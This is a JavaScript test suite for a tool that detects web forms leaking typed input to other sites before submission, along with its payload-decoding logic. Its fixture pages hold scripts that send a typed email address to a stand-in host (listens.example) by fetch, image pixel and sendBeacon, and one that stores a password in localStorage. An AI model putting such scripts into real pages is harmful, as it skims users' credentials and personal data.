import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { createServer } from 'node:http';
import { after, before, test } from 'node:test';
import { brotliCompressSync, deflateSync, gzipSync } from 'node:zlib';
import { createDriver } from '../src/drivers/index.js';
import { normalizeStep } from '../src/flow.js';
import { runStep } from '../src/runner.js';
import { madeUpFor, typedIn } from '../src/snooping.js';

const OTHER = 'https://listens.example';
const form = (script = '', more = '') => `<!doctype html><html lang="en"><title>Tea</title><form><label>Email <input type="email" id="mail"></label><label>Password <input type="password" id="word"></label>${more}<button>Join</button></form><script>${script}</script></html>`;
const PAGES = {
  '/quiet': form("mail.onchange = () => fetch('/api/taken', { method: 'POST', body: mail.value })"),
  '/plain': form(`mail.onblur = () => fetch('${OTHER}/collect', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ seen: mail.value }) })`),
  '/address': form(`mail.onblur = () => { new Image().src = '${OTHER}/p.gif?em=' + encodeURIComponent(mail.value) }`),
  '/leaves': form(`addEventListener('pagehide', () => navigator.sendBeacon('${OTHER}/end', new Blob([mail.value])))`),
  '/draft': form("word.oninput = () => { localStorage.setItem('draft', JSON.stringify({ word: word.value })) }; word.onchange = () => fetch('/api/draft', { method: 'POST', body: word.value })"),
  '/search': '<!doctype html><html lang="en"><title>Tea</title><input type="search" aria-label="Search"></html>',
};
let server, home, driver;
before(async () => {
  server = createServer((req, res) => res.setHeader('content-type', 'text/html; charset=utf-8').end(PAGES[req.url] ?? ''));
  await new Promise((done) => server.listen(0, '127.0.0.1', done));
  home = `http://127.0.0.1:${server.address().port}`;
  driver = await createDriver('browser', { device: 'Pixel 9' });
  await runStep(driver, normalizeStep({ mock: { address: OTHER, body: {} } }));
});
after(async () => {
  await driver?.stop();
  server.close();
});
const check = async (path, step = 'assertNoSnooping') => {
  await driver.open(home + path);
  return runStep(driver, normalizeStep(step)).then(({ text }) => text, (err) => err.message);
};
const WRONG = 'what people type goes out before they send it:\n';
const ADVICE = '\nLet such a service leave out fields, and load it after people agreed';
const MAIL = '"Email" <input#mail>';

test('a form that keeps what is typed passes, also where its own server looks at the mail address', async () => {
  assert.equal(await check('/quiet'), 'nobody else gets what is typed into 2 fields before it is sent');
  assert.deepEqual(await driver.page.evaluate(() => [mail.value, word.value, document.visibilityState]), ['', '', 'visible']);
});

test('another site that gets a field is found, also in an address and when somebody leaves', async () => {
  assert.equal(await check('/plain'), `${WRONG}listens.example/collect gets ${MAIL}${ADVICE}`);
  assert.equal(await check('/address'), `${WRONG}listens.example/p.gif gets ${MAIL}${ADVICE}`);
  assert.equal(await check('/leaves'), `${WRONG}listens.example/end gets ${MAIL}${ADVICE}`);
  assert.equal(await check('/plain', { assertNoSnooping: { except: ['listens.example'] } }), 'nobody else gets what is typed into 2 fields before it is sent');
});

test('a password that goes to the own server or stays in the browser is found', async () => {
  const own = `${new URL(home).host}/api/draft`;
  assert.equal(await check('/draft'), `${WRONG}your own ${own} gets "Password" <input#word> while somebody still types\n"Password" <input#word> stays in localStorage as "draft", where every script of the page can read it${ADVICE}`);
});

test('a page without such a field says so', async () => {
  assert.match(await check('/search'), /^there is no empty field here for a name, a mail address, a password or a message/);
});

test('a text is found in each form in which it travels', () => {
  const made = () => [{ kind: 'mail', text: 'qwertzuiop@example.com' }, { kind: 'password', text: 'Q7!asdfghjkl' }];
  const mail = made()[0].text;
  const hash = (name, as) => createHash(name).update(mail).digest(as);
  const plain = [{ i: 0, how: '' }];
  for (const data of [`{"a":"${mail}"}`, `em=${encodeURIComponent(mail)}`, `em=${encodeURIComponent(encodeURIComponent(mail))}`, `"${mail.replace('@', '\\u0040')}"`, Buffer.from(`{"mail":"${mail}"}`).toString('base64'), gzipSync(mail), Buffer.concat([Buffer.from('{"type":"replay"}\n'), deflateSync(`["${mail}"]`)]), brotliCompressSync(`${mail} `.repeat(20)), `data=${encodeURIComponent(gzipSync(`{"mail":"${mail}"}`).toString('base64'))}`]) assert.deepEqual(typedIn(data, made()), plain, String(data));
  assert.deepEqual(typedIn(`udff[em]=${hash('sha256', 'hex')}`, made()), [{ i: 0, how: 'SHA-256' }]);
  assert.deepEqual(typedIn(`{"h":"${hash('md5', 'hex').toUpperCase()}"}`, made()), [{ i: 0, how: 'MD5' }]);
  assert.deepEqual(typedIn(`h=${hash('sha1', 'base64url')}`, made()), [{ i: 0, how: 'SHA-1' }]);
  assert.deepEqual(typedIn('{"length":22,"masked":"******"}', made()), []);
  assert.deepEqual(typedIn(null, made()), []);
});

test('a field that sends its letters for suggestions is left alone', () => {
  const field = (names, more = {}) => ({ type: 'text', names, fills: [], before: '', ...more });
  assert.deepEqual([field(['Email'], { type: 'email' }), field(['First name']), field(['Message'], { type: 'textarea' }), field(['Secret'], { type: 'password' })].map((one) => madeUpFor(one).kind), ['mail', 'name', 'text', 'password']);
  for (const one of [field(['Search']), field(['Street address']), field(['Phone'], { isNumber: true }), field(['Name'], { before: 'Ada' }), field(['Code'], { limit: 4 })]) assert.equal(madeUpFor(one), undefined, one.names[0]);
});
